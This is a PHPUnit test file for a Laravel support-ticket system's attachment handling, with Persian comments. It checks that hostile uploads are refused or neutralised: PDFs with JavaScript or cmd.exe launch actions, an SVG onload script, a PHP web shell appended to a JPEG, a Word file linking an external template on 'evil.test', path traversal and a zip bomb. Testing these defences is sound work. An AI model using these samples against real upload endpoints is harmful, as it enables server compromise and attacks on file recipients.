<?php

namespace Tests\Feature;

use App\Enums\UserRole;
use App\Models\SupportTicket;
use App\Models\SupportTicketFile;
use App\Models\User;
use App\Services\Security\FileInspector;
use App\Support\PrivateFiles;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Http\UploadedFile;
use Illuminate\Support\Facades\Storage;
use Illuminate\Testing\TestResponse;
use PHPUnit\Framework\Attributes\DataProvider;
use Tests\TestCase;
use ZipArchive;

/** فایل‌های تیکت و گفت‌وگوی پیام‌رسانی («جزئیات ۳»، بندِ ۵) */
class TicketFilesTest extends TestCase
{
    use RefreshDatabase;

    private const PDF = "%PDF-1.4\n1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj\n2 0 obj<</Type/Pages/Kids[]/Count 0>>endobj\ntrailer<</Root 1 0 R>>\n%%EOF";

    private User $user;

    private User $admin;

    protected function setUp(): void
    {
        parent::setUp();
        Storage::fake(PrivateFiles::name());
        $this->user = User::factory()->create(['complex_id' => null, 'role' => UserRole::Owner, 'is_active' => true, 'name' => 'زهرا رئیسی']);
        $this->admin = User::factory()->create(['complex_id' => null, 'role' => UserRole::SuperAdmin, 'is_active' => true]);
    }

    public function test_a_message_takes_up_to_five_files_and_both_sides_read_them(): void
    {
        $files = [
            UploadedFile::fake()->image('one.jpg', 40, 40), UploadedFile::fake()->image('two.png', 40, 40),
            $this->file('سند.pdf', self::PDF), $this->office('نامه.docx', 'word/document.xml'), $this->office('جدول.xlsx', 'xl/workbook.xml'),
        ];
        $id = $this->open(['attachments' => $files])->assertCreated()->json('ticket.id');
        $this->assertSame(5, SupportTicketFile::count());

        $mine = $this->as($this->user)->getJson("/api/v1/support/tickets/{$id}")->assertOk()->json('messages.0.files');
        $this->assertSame(['one.jpg', 'two.png', 'سند.pdf', 'نامه.docx', 'جدول.xlsx'], array_column($mine, 'name'));
        $this->assertSame([true, true, false, false, false], array_column($mine, 'image'));

        $this->assertSame('inline', $this->get($mine[0]['url'])->assertOk()->headers->get('Content-Disposition'));
        // PDF هم در مرورگر باز نمی‌شود
        $pdf = $this->get($mine[2]['url'])->assertOk();
        $this->assertStringStartsWith('attachment', (string) $pdf->headers->get('Content-Disposition'));
        $this->assertSame('nosniff', $pdf->headers->get('X-Content-Type-Options'));

        $theirs = $this->as($this->admin)->getJson("/api/v1/system/tickets/{$id}")->assertOk()->json('messages.0.files');
        $this->get($theirs[3]['url'])->assertOk();

        $stranger = User::factory()->create(['complex_id' => null, 'role' => UserRole::Owner, 'is_active' => true]);
        $this->as($stranger)->get($mine[0]['url'])->assertNotFound();
        $this->as($stranger)->get($theirs[0]['url'])->assertForbidden();
        // شناسه‌ی فایلِ دیگری از راهِ تیکتِ خودم باز نمی‌شود
        $own = $this->open([], $stranger)->json('ticket.id');
        $this->as($stranger)->get("/api/v1/support/tickets/{$own}/files/".SupportTicketFile::firstOrFail()->id)->assertNotFound();

        $this->travel(61)->seconds();
        $this->open(['title' => 'شش فایل', 'attachments' => array_map(fn (int $i) => UploadedFile::fake()->image("$i.png", 10, 10), range(1, 6))])
            ->assertStatus(422)->assertJsonValidationErrors('attachments');
    }

    /** @return iterable<string, array{string, string}> */
    public static function dangerous(): iterable
    {
        $pdf = fn (string $extra): string => str_replace('/Type/Catalog', '/Type/Catalog'.$extra, self::PDF);
        yield 'اسکریپت در PDF' => ['a.pdf', $pdf('/OpenAction<</S/JavaScript/JS(app.alert(1))>>')];
        yield 'نام شکسته‌ی اسکریپت' => ['a.pdf', $pdf('/OpenAction<</S/J#61vaScript>>')];
        yield 'اجرای برنامه' => ['a.pdf', $pdf('/AA<</S/Launch/F(cmd.exe)>>')];
        yield 'فایل جاسازی‌شده' => ['a.pdf', $pdf('/Names<</EmbeddedFiles 5 0 R>>')];
        yield 'رمزدار' => ['a.pdf', str_replace('trailer<<', 'trailer<</Encrypt 9 0 R', self::PDF)];
        yield 'پنهان در جریان فشرده' => ['a.pdf', str_replace('trailer', "5 0 obj<</Type/ObjStm/Filter/FlateDecode>>stream\n".gzcompress('7 0 <</S/JavaScript/JS(x)>>')."\nendstream endobj\ntrailer", self::PDF)];
        yield 'PDF ناقص' => ['a.pdf', "%PDF-1.4\nhello"];
        yield 'محتوای HTML با نام PDF' => ['a.pdf', '<html><script>alert(1)</script></html>'];
        yield 'محتوای متنی با نام عکس' => ['a.png', 'not an image'];
        yield 'قالب قدیمی آفیس' => ['a.doc', "\xD0\xCF\x11\xE0\xA1\xB1\x1A\xE1".str_repeat("\0", 600)];
        yield 'SVG' => ['a.svg', '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>'];
        yield 'PHP' => ['a.php', '<?php echo 1;'];
    }

    #[DataProvider('dangerous')]
    public function test_a_dangerous_file_is_refused_and_nothing_is_stored(string $name, string $content): void
    {
        $this->open(['attachments' => [$this->file($name, $content)]])->assertStatus(422)->assertJsonValidationErrors('attachments.0');
        $this->assertSame([], Storage::disk(PrivateFiles::name())->allFiles());
        $this->assertSame(0, SupportTicket::count());
    }

    public function test_office_files_with_active_content_are_refused(): void
    {
        $rels = '<Relationships><Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/%s" Target="http://evil.test/x" TargetMode="External"/></Relationships>';
        $main = 'word/document.xml';

        foreach ([
            'ماکرو' => $this->office('a.docx', $main, ['word/vbaProject.bin' => 'x']),
            'شیء جاسازی‌شده' => $this->office('a.docx', $main, ['word/embeddings/oleObject1.bin' => 'x']),
            'الگوی بیرونی' => $this->office('a.docx', $main, ['word/_rels/settings.xml.rels' => sprintf($rels, 'attachedTemplate')]),
            'پسوند دیگر' => $this->office('a.xlsx', $main),
            'خروج از پوشه' => $this->office('a.docx', $main, ['../../evil.txt' => 'x']),
            'بمب زیپ' => $this->office('a.docx', $main, [], 90 * 1024 * 1024),
        ] as $case => $file) {
            $this->assertNotNull(FileInspector::problem($file), $case);
        }

        // پیوندِ عادی در متن و تنظیمِ چاپگرِ اکسل بی‌خطرند
        $this->assertNull(FileInspector::problem($this->office('a.docx', $main, ['word/_rels/document.xml.rels' => sprintf($rels, 'hyperlink')])));
        $this->assertNull(FileInspector::problem($this->office('a.xlsx', 'xl/workbook.xml', ['xl/printerSettings/printerSettings1.bin' => 'x'])));
    }

    /** کدی که به تهِ عکس چسبیده با بازنویسیِ پیکسل‌ها از بین می‌رود */
    public function test_an_image_is_rebuilt_so_hidden_code_does_not_survive(): void
    {
        $image = UploadedFile::fake()->image('photo.jpg', 60, 40);
        $content = file_get_contents($image->getRealPath()).'<?php system($_GET["c"]); ?>';
        $this->open(['attachments' => [$this->file('photo.jpg', $content)]])->assertCreated();

        $stored = Storage::disk(PrivateFiles::name())->get(SupportTicketFile::firstOrFail()->path);
        $this->assertStringNotContainsString('<?php', (string) $stored);
        $this->assertSame([60, 40], array_slice((array) getimagesizefromstring((string) $stored), 0, 2));
    }

    /** ضدبدافزارِ تنظیم‌شده‌ای که جواب نمی‌دهد «سالم» به حساب نمی‌آید */
    public function test_a_configured_scanner_that_is_down_refuses_the_file(): void
    {
        config(['services.clamav.socket' => 'tcp://127.0.0.1:1']);
        $this->assertStringContainsString('بررسی امنیتی', (string) FileInspector::problem($this->file('a.pdf', self::PDF)));
    }

    public function test_the_chat_shows_what_is_seen_and_what_is_new(): void
    {
        $id = $this->open([])->json('ticket.id');
        $this->assertFalse($this->as($this->user)->getJson("/api/v1/support/tickets/{$id}")->json('messages.0.seen'));
        $this->assertTrue($this->as($this->admin)->getJson('/api/v1/system/tickets')->json('data.0.isUnseen'));

        $this->travel(5)->seconds();
        $this->getJson("/api/v1/system/tickets/{$id}")->assertOk();
        $this->assertFalse($this->getJson('/api/v1/system/tickets')->json('data.0.isUnseen'));
        $this->assertTrue($this->as($this->user)->getJson("/api/v1/support/tickets/{$id}")->json('messages.0.seen'));

        // پیامِ فقط‌فایل پذیرفته می‌شود و پیامِ خالی نه
        $this->travel(5)->seconds();
        $this->post("/api/v1/support/tickets/{$id}/messages", ['attachments' => [UploadedFile::fake()->image('a.png', 9, 9)]], ['Accept' => 'application/json'])->assertCreated();
        $this->postJson("/api/v1/support/tickets/{$id}/messages", ['body' => ''])->assertStatus(422);
        $this->assertTrue($this->as($this->admin)->getJson('/api/v1/system/tickets')->json('data.0.isUnseen'));
    }

    public function test_search_forgives_spelling_on_both_sides(): void
    {
        $id = $this->open(['title' => 'مسئله‌ی مستأجر جدید', 'body' => 'قبض واحد ۱۲ دو بار ثبت شده است'])->json('ticket.id');

        foreach (['مستاجر', 'جدید مستاجر', 'مساله' => false, 'قبض 12', "T-{$id}", 'چیز دیگر' => false] as $key => $value) {
            [$q, $found] = is_string($key) ? [$key, $value] : [$value, true];
            $this->assertCount($found ? 1 : 0, $this->as($this->user)->getJson('/api/v1/support/tickets?q='.urlencode($q))->assertOk()->json('data'), $q);
        }
        $this->assertCount(1, $this->as($this->admin)->getJson('/api/v1/system/tickets?q='.urlencode('رییسی'))->json('data'));
        $this->assertCount(0, $this->as($this->user)->getJson('/api/v1/support/tickets?state=closed')->json('data'));
        $this->assertCount(1, $this->getJson('/api/v1/support/tickets?state=open')->json('data'));
    }

    /** @param  array<string, mixed>  $overrides */
    private function open(array $overrides, ?User $user = null): TestResponse
    {
        return $this->as($user ?? $this->user)->post('/api/v1/support/tickets', [
            'title' => 'ورود کار نمی‌کند', 'topic' => 'account', 'body' => 'متن کامل درخواست با جزئیات', ...$overrides,
        ], ['Accept' => 'application/json']);
    }

    private function file(string $name, string $content): UploadedFile
    {
        $path = (string) tempnam(sys_get_temp_dir(), 'tkt');
        file_put_contents($path, $content);

        return new UploadedFile($path, $name, null, null, true);
    }

    /** @param  array<string, string>  $extra */
    private function office(string $name, string $main, array $extra = [], int $bomb = 0): UploadedFile
    {
        $path = (string) tempnam(sys_get_temp_dir(), 'tkt');
        $zip = new ZipArchive;
        $zip->open($path, ZipArchive::OVERWRITE);
        foreach (['[Content_Types].xml' => '<Types/>', $main => '<x/>', ...$extra] as $entry => $content) {
            $zip->addFromString($entry, $content);
        }
        // حجمِ بزرگ از فایلِ خالی می‌آید، نه از رشته‌ای در حافظه (CI ِ e87654c حافظه کم آورد)
        $big = tmpfile();
        if ($bomb > 0) {
            ftruncate($big, $bomb);
            $zip->addFile(stream_get_meta_data($big)['uri'], 'word/big.xml');
        }
        $zip->close();

        return new UploadedFile($path, $name, null, null, true);
    }

    private function as(User $user): static
    {
        $this->flushSession();
        $this->app['auth']->forgetGuards();

        return $this->actingAs($user);
    }
}
